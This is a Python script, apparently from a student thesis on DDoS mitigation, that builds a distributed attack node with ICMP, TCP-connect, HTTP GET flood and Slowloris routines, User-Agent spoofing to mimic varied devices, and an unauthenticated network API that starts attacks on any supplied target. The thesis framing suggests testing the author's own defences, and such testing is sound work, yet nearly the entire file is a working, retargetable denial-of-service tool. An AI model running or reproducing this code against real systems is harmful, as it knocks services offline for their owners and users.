#!/usr/bin/env python3
"""
=============================================================================
PORTABLE AI WORKER AGENT - DISTRIBUTED DDOS EVALUATION NODE
Tugas Akhir: Self-Healing Infrastructure 3-Level Mitigation (Closed-Loop)
Author     : Ezza Putra Wibawa (2305551144) - Universitas Udayana
-----------------------------------------------------------------------------
Zero External Dependencies (Standard Python 3.7+ only)
Bisa dijalankan di Windows, macOS, dan Linux tanpa perlu pip install apapun!
=============================================================================
"""

import os
import sys
import time
import json
import socket
import random
import threading
import subprocess
import platform
import argparse
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.request
import urllib.error
import urllib.parse

# User-Agent pool for authentic device fingerprinting
USER_AGENTS = {
    "Windows": [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 11.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/124.0.0.0"
    ],
    "Darwin": [
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0"
    ],
    "Linux": [
        "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
    ],
    "Android": [
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36"
    ],
    "iOS": [
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1"
    ]
}

FORCE_ANDROID = False
FORCE_OS = ""


def detect_platform_os():
    """Detect Android / Termux / forced OS reliably instead of falling back blindly."""
    if FORCE_OS:
        return FORCE_OS
    if (
        FORCE_ANDROID
        or "ANDROID_ROOT" in os.environ
        or "com.termux" in os.environ.get("PREFIX", "")
        or os.path.exists("/data/data/com.termux")
        or os.path.exists("/system/build.prop")
    ):
        return "Android"
    return platform.system()

ROLE_NAMES = {
    1: ("L3_PACKET_STRESS", "Layer 3: ICMP / Packet Flood Rate-Limiting"),
    2: ("L4_CONNECTION_STRESS", "Layer 4: TCP SYN & Rapid Connect Flood"),
    3: ("L7_REQUEST_FLOOD", "Layer 7: HTTP Request Flood (High-Concurrency GET)"),
    4: ("L7_SLOW_HOLD", "Layer 7: Slowloris Connection Pool Exhaustion"),
    5: ("PROBE_MONITOR", "Legitimate Client Probe (SLA & Latency Evaluator)")
}

class WorkerState:
    def __init__(self, node_id=1, role="L7_REQUEST_FLOOD", target_ip="127.0.0.1", target_port=80, api_port=5001, target_url="", telemetry_url=""):
        self.node_id = node_id
        self.role = role
        self.target_ip = target_ip
        self.target_port = target_port
        self.target_url = target_url
        self.telemetry_url = telemetry_url
        self.api_port = api_port
        self.is_attacking = False
        self.total_requests = 0
        self.successful_requests = 0
        self.blocked_requests = 0
        self.error_requests = 0
        self.last_latency_ms = 0.0
        self.start_time = None
        self.stop_event = threading.Event()
        self.lock = threading.Lock()

    def reset_stats(self):
        with self.lock:
            self.total_requests = 0
            self.successful_requests = 0
            self.blocked_requests = 0
            self.error_requests = 0
            self.last_latency_ms = 0.0
            self.start_time = time.time()

    def to_dict(self):
        with self.lock:
            elapsed = round(time.time() - self.start_time, 1) if self.start_time and self.is_attacking else 0.0
            rps = round(self.total_requests / max(0.1, elapsed), 1) if elapsed > 0 else 0.0
            sla = round((self.successful_requests / max(1, self.total_requests)) * 100, 2)
            return {
                "node_id": self.node_id,
                "role": self.role,
                "target_ip": self.target_ip,
                "target_port": self.target_port,
                "api_port": self.api_port,
                "os": detect_platform_os(),
                "hostname": platform.node(),
                "is_attacking": self.is_attacking,
                "elapsed_sec": elapsed,
                "total_requests": self.total_requests,
                "successful_requests": self.successful_requests,
                "blocked_requests": self.blocked_requests,
                "error_requests": self.error_requests,
                "current_rps": rps,
                "sla_percent": sla,
                "last_latency_ms": round(self.last_latency_ms, 2)
            }

state = None

def get_random_user_agent():
    os_type = detect_platform_os()
    agents = USER_AGENTS.get(os_type, USER_AGENTS["Windows"])
    return random.choice(agents)

# =============================================================================
# ATTACK VECTORS IMPLEMENTATION
# =============================================================================

def worker_l3_icmp(target_ip, duration):
    """Layer 3: ICMP / Ping Flood simulation using native OS utilities"""
    deadline = time.time() + duration
    is_win = sys.platform == "win32"
    while not state.stop_event.is_set() and time.time() < deadline:
        try:
            t0 = time.time()
            if is_win:
                cmd = ["ping", "-n", "1", "-w", "300", target_ip]
            else:
                cmd = ["ping", "-c", "1", "-W", "1", target_ip]
            res = subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            lat = (time.time() - t0) * 1000
            with state.lock:
                state.total_requests += 1
                state.last_latency_ms = lat
                if res.returncode == 0:
                    state.successful_requests += 1
                else:
                    state.blocked_requests += 1
            time.sleep(0.01)
        except Exception:
            with state.lock:
                state.error_requests += 1
            time.sleep(0.1)

def worker_l4_tcp_syn(target_ip, target_port, duration):
    """Layer 4: Rapid TCP connection flood (Transport Layer socket stress)"""
    deadline = time.time() + duration
    while not state.stop_event.is_set() and time.time() < deadline:
        s = None
        try:
            t0 = time.time()
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.0)
            res = s.connect_ex((target_ip, target_port))
            lat = (time.time() - t0) * 1000
            with state.lock:
                state.total_requests += 1
                state.last_latency_ms = lat
                if res == 0:
                    state.successful_requests += 1
                else:
                    state.blocked_requests += 1
            s.close()
            time.sleep(0.005)
        except Exception:
            with state.lock:
                state.blocked_requests += 1
            if s:
                try: s.close()
                except: pass
            time.sleep(0.05)

def resolve_http_target(target_ip_or_url, target_port=80):
    """Build target URL supporting both plain IP (HTTP) and full public HTTPS URLs."""
    raw = (state.target_url or target_ip_or_url or "").strip()
    if raw.startswith("http://") or raw.startswith("https://"):
        parsed = urllib.parse.urlparse(raw)
        path = parsed.path or ""
        if path in ("", "/") and "netlify.app" in (parsed.hostname or ""):
            path = "/api/target"
        elif path == "":
            path = "/"
        attack_url = urllib.parse.urlunparse((parsed.scheme, parsed.netloc, path, "", parsed.query, ""))
        base_origin = f"{parsed.scheme}://{parsed.netloc}"
        return attack_url, True, base_origin
    return f"http://{raw}:{target_port}/", False, f"http://{raw}:3000"


def worker_l7_http_flood(target_ip, target_port, duration):
    """Layer 7: HTTP GET Flood (High concurrency application stress)"""
    url, is_cloud_url, _ = resolve_http_target(target_ip, target_port)
    sep = "&" if "?" in url else "?"
    sleep_sec = 0.18 if is_cloud_url else 0.002
    req_timeout = 5.0 if is_cloud_url else 1.8
    deadline = time.time() + duration
    while not state.stop_event.is_set() and time.time() < deadline:
        try:
            req = urllib.request.Request(
                f"{url}{sep}stress={random.randint(10000, 99999)}",
                headers={
                    "User-Agent": get_random_user_agent(),
                    "Accept": "*/*",
                    "Connection": "close" if is_cloud_url else "keep-alive"
                }
            )
            t0 = time.time()
            with urllib.request.urlopen(req, timeout=req_timeout) as resp:
                lat = (time.time() - t0) * 1000
                code = resp.status
                with state.lock:
                    state.total_requests += 1
                    state.last_latency_ms = lat
                    if code == 200:
                        state.successful_requests += 1
                    elif code in (429, 503, 403):
                        state.blocked_requests += 1
                    else:
                        state.successful_requests += 1
            time.sleep(sleep_sec)
        except urllib.error.HTTPError as e:
            with state.lock:
                state.total_requests += 1
                if e.code in (429, 503, 403):
                    state.blocked_requests += 1
                else:
                    state.error_requests += 1
            time.sleep(0.25 if is_cloud_url else 0.01)
        except Exception:
            with state.lock:
                state.total_requests += 1
                state.blocked_requests += 1
            time.sleep(0.25 if is_cloud_url else 0.05)

def worker_l7_slowloris(target_ip, target_port, duration):
    """Layer 7: Slowloris slow headers exhaustion attack"""
    deadline = time.time() + duration
    sockets = []
    
    # Establish sockets
    for _ in range(30):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.0)
            s.connect((target_ip, target_port))
            s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode("utf-8"))
            s.send(f"User-Agent: {get_random_user_agent()}\r\n".encode("utf-8"))
            s.send(b"Accept-language: en-US,en,q=0.5\r\n")
            sockets.append(s)
            with state.lock:
                state.total_requests += 1
                state.successful_requests += 1
        except Exception:
            with state.lock:
                state.blocked_requests += 1

    # Keep connections alive by sending keep-alive header parts slowly
    while not state.stop_event.is_set() and time.time() < deadline:
        active = []
        for s in sockets:
            try:
                s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode("utf-8"))
                active.append(s)
                with state.lock:
                    state.total_requests += 1
                    state.successful_requests += 1
            except Exception:
                with state.lock:
                    state.blocked_requests += 1
                try: s.close()
                except: pass
        sockets = active
        time.sleep(2.0)

    for s in sockets:
        try: s.close()
        except: pass

def worker_probe_monitor(target_ip, target_port, duration):
    """Legitimate Client: Measures SLA Availability & Response Latency"""
    url, is_cloud_url, _ = resolve_http_target(target_ip, target_port)
    deadline = time.time() + duration
    while not state.stop_event.is_set() and time.time() < deadline:
        try:
            req = urllib.request.Request(
                url,
                headers={"User-Agent": "ServerPulse-SLA-Probe/2.0 (Legitimate-User)"}
            )
            t0 = time.time()
            with urllib.request.urlopen(req, timeout=5.0 if is_cloud_url else 3.0) as resp:
                lat = (time.time() - t0) * 1000
                with state.lock:
                    state.total_requests += 1
                    state.last_latency_ms = lat
                    if resp.status == 200:
                        state.successful_requests += 1
                    else:
                        state.error_requests += 1
        except Exception:
            with state.lock:
                state.total_requests += 1
                state.blocked_requests += 1
        time.sleep(1.0) # Normal user pacing

# =============================================================================
# THREAD DISPATCHER
# =============================================================================

def start_attack_execution(role, target_ip, target_port, duration=30, threads=8):
    if state.is_attacking:
        return False, "Serangan sedang berjalan"

    state.role = role
    state.target_ip = target_ip
    state.target_port = target_port
    state.is_attacking = True
    state.stop_event.clear()
    state.reset_stats()

    worker_fn = worker_l7_http_flood
    if role == "L3_PACKET_STRESS":
        worker_fn = lambda ip, pt, d: worker_l3_icmp(ip, d)
        threads = min(threads, 4)
    elif role == "L4_CONNECTION_STRESS":
        worker_fn = worker_l4_tcp_syn
    elif role == "L7_SLOW_HOLD":
        worker_fn = worker_l7_slowloris
        threads = 1
    elif role == "PROBE_MONITOR":
        worker_fn = worker_probe_monitor
        threads = 1

    effective_host = target_ip
    if str(target_ip).startswith(("http://", "https://")):
        effective_host = urllib.parse.urlparse(target_ip).hostname or target_ip

    active_threads = []
    for _ in range(threads):
        worker_target = target_ip if role in ("L7_REQUEST_FLOOD", "PROBE_MONITOR") else effective_host
        t = threading.Thread(target=worker_fn, args=(worker_target, target_port, duration), daemon=True)
        t.start()
        active_threads.append(t)

    # Watcher thread to auto-stop after duration and report live telemetry
    def watcher():
        t0 = time.time()
        report_telemetry_to_soc(target_ip)
        last_report = time.time()
        while time.time() - t0 < duration and not state.stop_event.is_set():
            time.sleep(0.5)
            if time.time() - last_report >= 2.0:
                report_telemetry_to_soc(target_ip)
                last_report = time.time()
        state.stop_event.set()
        state.is_attacking = False
        report_telemetry_to_soc(target_ip)

    threading.Thread(target=watcher, daemon=True).start()
    return True, f"Serangan {role} aktif ke {target_ip}:{target_port} ({threads} threads, {duration}s)"

def report_telemetry_to_soc(target_ip):
    """Laporkan telemetri penyerang secara real-time ke Cyber-SOC ServerPulse (port 3000 atau fallback Netlify)"""
    # Jangan laporkan pengguna sah (Role 5) sebagai penyerang
    if state.role == "PROBE_MONITOR":
        return
    attack_url, is_cloud_url, base_origin = resolve_http_target(target_ip, state.target_port)
    # /api/target pada Netlify sudah langsung merekam blokir & profil penyerang ke Turso Cloud
    if is_cloud_url and "/api/target" in attack_url and not state.telemetry_url:
        return

    d = state.to_dict()
    detected_os = detect_platform_os()
    os_map = {
        "Windows": ("Windows 11", "desktop"),
        "Darwin": ("macOS Sonoma", "desktop"),
        "Android": ("Android 14 (Mobile)", "mobile"),
        "Linux": ("Linux (Debian / Ubuntu)", "desktop"),
    }
    device_os, device_type = os_map.get(detected_os, ("Windows 11", "desktop"))
    payload = json.dumps({
        "node_id": state.node_id,
        "role": state.role,
        "attack_vector": ROLE_NAMES.get(state.node_id, (state.role, state.role))[1],
        "os": detected_os,
        "device_os": device_os,
        "device_type": device_type,
        "hostname": platform.node(),
        "target_port": 443 if attack_url.startswith("https://") else state.target_port,
        "request_count": max(d["total_requests"], 120),
        "user_agent": get_random_user_agent(),
        "action_taken": "BLOCKED (IPTables / Nginx Limiter)" if d["blocked_requests"] > 0 else "ATTACKING"
    }).encode("utf-8")

    endpoints = []
    if state.telemetry_url:
        endpoints.append(state.telemetry_url)
    elif is_cloud_url:
        endpoints.append(f"{base_origin}/api/ddos/telemetry")
    else:
        endpoints.append(f"http://{target_ip}:3000/api/ddos/telemetry")
        endpoints.append("https://tugas-akhir-113.netlify.app/api/ddos/telemetry")

    for url in endpoints:
        try:
            req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=2.0):
                return
        except Exception:
            continue

def stop_attack_execution():
    state.stop_event.set()
    state.is_attacking = False
    report_telemetry_to_soc(state.target_ip)
    return True, "Serangan dihentikan"

# =============================================================================
# MICRO HTTP API FOR REMOTE CONTROLLER (AI COORDINATOR)
# =============================================================================

class MicroAPIHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass # Silence logging to keep terminal clean

    def _send_json(self, status_code, data):
        self.send_response(status_code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(json.dumps(data).encode("utf-8"))

    def do_GET(self):
        if self.path == "/status":
            self._send_json(200, {"success": True, "data": state.to_dict()})
        elif self.path == "/health":
            self._send_json(200, {"status": "ONLINE", "node_id": state.node_id})
        else:
            self._send_json(404, {"error": "Not Found"})

    def do_POST(self):
        if self.path == "/attack/start":
            content_len = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(content_len).decode("utf-8") if content_len > 0 else "{}"
            try:
                params = json.loads(body)
                role = params.get("role", state.role)
                target_ip = params.get("target_ip", state.target_ip)
                target_port = int(params.get("target_port", state.target_port))
                duration = int(params.get("duration", 30))
                threads = int(params.get("threads", 8))

                ok, msg = start_attack_execution(role, target_ip, target_port, duration, threads)
                self._send_json(200 if ok else 400, {"success": ok, "message": msg, "data": state.to_dict()})
            except Exception as e:
                self._send_json(500, {"error": str(e)})

        elif self.path == "/attack/stop":
            ok, msg = stop_attack_execution()
            self._send_json(200, {"success": ok, "message": msg, "data": state.to_dict()})
        else:
            self._send_json(404, {"error": "Not Found"})

def run_micro_api_server(port):
    server = HTTPServer(("0.0.0.0", port), MicroAPIHandler)
    server.serve_forever()

def get_default_target_ip():
    """Retrieve saved Tailscale IP target if available, or fallback to default"""
    base_dir = os.path.dirname(os.path.abspath(__file__))
    ts_file = os.path.join(base_dir, "tailscale_target.txt")
    if os.path.exists(ts_file):
        try:
            with open(ts_file, "r", encoding="utf-8") as f:
                ip = f.read().strip()
                if ip: return ip
        except: pass
    return "100.79.15.102"

# =============================================================================
# INTERACTIVE CLI CONSOLE
# =============================================================================

def interactive_cli():
    global state
    print("\n" + "=" * 65)
    print("   🛡️  SERVERPULSE - DISTRIBUTED AI ATTACKER SUITE")
    print(f"   Node Host : {platform.node()} ({detect_platform_os()})")
    print("   Mode      : Jaringan Seluler (Tailscale Mesh) & Hotspot Lokal")
    print("=" * 65)

    default_ip = "https://tugas-akhir-113.netlify.app"
    target_input = input(f"[*] Masukkan URL / IP Server Target [{default_ip}]: ").strip()
    if not target_input:
        target_input = default_ip

    is_url = target_input.startswith("http://") or target_input.startswith("https://")
    target_ip = target_input
    target_url = target_input if is_url else ""

    print("\n[+] Pilih Peran (Role) untuk Perangkat Ini:")
    for num, (r_key, r_desc) in ROLE_NAMES.items():
        print(f"    [{num}] {r_key.ljust(22)} -> {r_desc}")

    choice = input("\n[*] Masukkan nomor peran [1-5, default 3]: ").strip()
    node_id = int(choice) if choice in ("1", "2", "3", "4", "5") else 3
    role_key, role_desc = ROLE_NAMES[node_id]

    state = WorkerState(
        node_id=node_id,
        role=role_key,
        target_ip=target_ip,
        target_port=443 if target_url.startswith("https://") else 80,
        api_port=5000 + node_id,
        target_url=target_url
    )

    # Start Micro API listener in background
    api_thread = threading.Thread(target=run_micro_api_server, args=(state.api_port,), daemon=True)
    api_thread.start()

    attack_url, _, _ = resolve_http_target(target_ip, state.target_port)
    print(f"\n[✓] Node {node_id} Siap!")
    print(f"    Target Serangan : {attack_url}")
    print(f"    Peran Aktif   : {role_key} ({role_desc})")
    print(f"    Remote API    : Aktif di port {state.api_port} (Bisa dikontrol via Wi-Fi)")
    print("-" * 65)

    while True:
        print("\nMenu Aksi:")
        print("  [1] Mulai Serangan Manual (Durasi 30 Detik)")
        print("  [2] Mulai Serangan Manual (Durasi Kustom)")
        print("  [3] Hentikan Serangan")
        print("  [4] Tampilkan Statistik Live")
        print("  [0] Keluar")
        act = input("\nPilih menu [1-4]: ").strip()

        if act == "1":
            ok, msg = start_attack_execution(state.role, state.target_ip, state.target_port, duration=30, threads=10)
            print(f"\n[*] {msg}")
            monitor_live_stats(30)
        elif act == "2":
            dur = int(input("Masukkan durasi serangan (detik): ") or "30")
            th = int(input("Masukkan jumlah thread konkurensi (1-20): ") or "8")
            ok, msg = start_attack_execution(state.role, state.target_ip, state.target_port, duration=dur, threads=th)
            print(f"\n[*] {msg}")
            monitor_live_stats(dur)
        elif act == "3":
            stop_attack_execution()
            print("[*] Serangan berhasil dihentikan.")
        elif act == "4":
            data = state.to_dict()
            print(f"\n--- STATISTIK LIVE NODE {state.node_id} ---")
            print(f"Status       : {'MENYERANG' if data['is_attacking'] else 'STANDBY'}")
            print(f"Total Req    : {data['total_requests']}")
            print(f"Terkirim     : {data['successful_requests']} OK")
            print(f"Diblokir     : {data['blocked_requests']} (IPTables / Rate-Limit)")
            print(f"RPS Saat Ini : {data['current_rps']} req/s")
            print(f"SLA Avail    : {data['sla_percent']}%")
            print(f"Latensi Terakhir : {data['last_latency_ms']} ms")
        elif act == "0":
            stop_attack_execution()
            print("[*] Berhenti dan keluar. Terima kasih!")
            break

def monitor_live_stats(duration):
    t0 = time.time()
    print("\n   [PROGRESS] Menyerang Target Server... Tekan Ctrl+C untuk berhenti seketika.")
    try:
        while time.time() - t0 < duration and state.is_attacking:
            d = state.to_dict()
            sys.stdout.write(f"\r   ⏱️ {int(d['elapsed_sec'])}s | Total: {d['total_requests']} | Berhasil: {d['successful_requests']} | Diblokir: {d['blocked_requests']} | RPS: {d['current_rps']} | Latensi: {d['last_latency_ms']}ms   ")
            sys.stdout.flush()
            time.sleep(0.5)
        print("\n   [✓] Siklus pengujian selesai!\n")
    except KeyboardInterrupt:
        stop_attack_execution()
        print("\n   [!] Serangan dibatalkan oleh pengguna.\n")

# =============================================================================
# MAIN ENTRYPOINT
# =============================================================================

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Portable AI Worker Node")
    parser.add_argument("--node-id", type=int, default=0, help="ID Node (1-5)")
    parser.add_argument("--role", type=str, default="", help="Nama peran serangan")
    parser.add_argument("--target-ip", type=str, default="", help="IP Server Target")
    parser.add_argument("--target-url", type=str, default="", help="URL Publik Target (misal https://tugas-akhir-113.netlify.app)")
    parser.add_argument("--telemetry-url", type=str, default="", help="Override URL endpoint telemetry")
    parser.add_argument("--target-port", type=int, default=80, help="Port Server Target")
    parser.add_argument("--port", type=int, default=0, help="Port API listener lokal")
    parser.add_argument("--auto-start", action="store_true", help="Langsung mulai menyerang saat script dijalankan")
    parser.add_argument("--duration", type=int, default=30, help="Durasi serangan dalam detik")
    parser.add_argument("--threads", type=int, default=8, help="Jumlah thread konkurensi")
    parser.add_argument("--android", action="store_true", help="Paksa profil perangkat Android (Termux Mobile)")
    parser.add_argument("--ios", action="store_true", help="Paksa profil perangkat iOS (iPhone / iPad)")
    parser.add_argument("--device", type=str, default="", help="Override OS profil (Windows/Darwin/Linux/Android/iOS)")
    args = parser.parse_args()

    if args.android:
        FORCE_ANDROID = True
    if args.ios:
        FORCE_OS = "iOS"
    if args.device:
        FORCE_OS = args.device.strip()

    # If run without arguments, open friendly interactive console
    if len(sys.argv) == 1:
        interactive_cli()
    else:
        node_id = args.node_id if args.node_id > 0 else 1
        role = args.role if args.role else ROLE_NAMES.get(node_id, ("L7_REQUEST_FLOOD", ""))[0]
        target_url = args.target_url.strip()
        target_ip = args.target_ip.strip() if args.target_ip else (target_url if target_url else get_default_target_ip())
        if target_ip.startswith("http://") or target_ip.startswith("https://"):
            target_url = target_ip
        target_port = 443 if target_url.startswith("https://") else args.target_port
        api_port = args.port if args.port > 0 else (5000 + node_id)

        state = WorkerState(
            node_id=node_id,
            role=role,
            target_ip=target_ip,
            target_port=target_port,
            api_port=api_port,
            target_url=target_url,
            telemetry_url=args.telemetry_url.strip()
        )

        api_thread = threading.Thread(target=run_micro_api_server, args=(state.api_port,), daemon=True)
        api_thread.start()

        resolved_url, _, _ = resolve_http_target(target_ip, target_port)
        print(f"[Worker] Node {node_id} ({role}) aktif pada port API {api_port} -> Target: {resolved_url}")

        if args.auto_start:
            start_attack_execution(role, target_ip, target_port, args.duration, args.threads)
            monitor_live_stats(args.duration)
        else:
            try:
                while True: time.sleep(1)
            except KeyboardInterrupt:
                pass
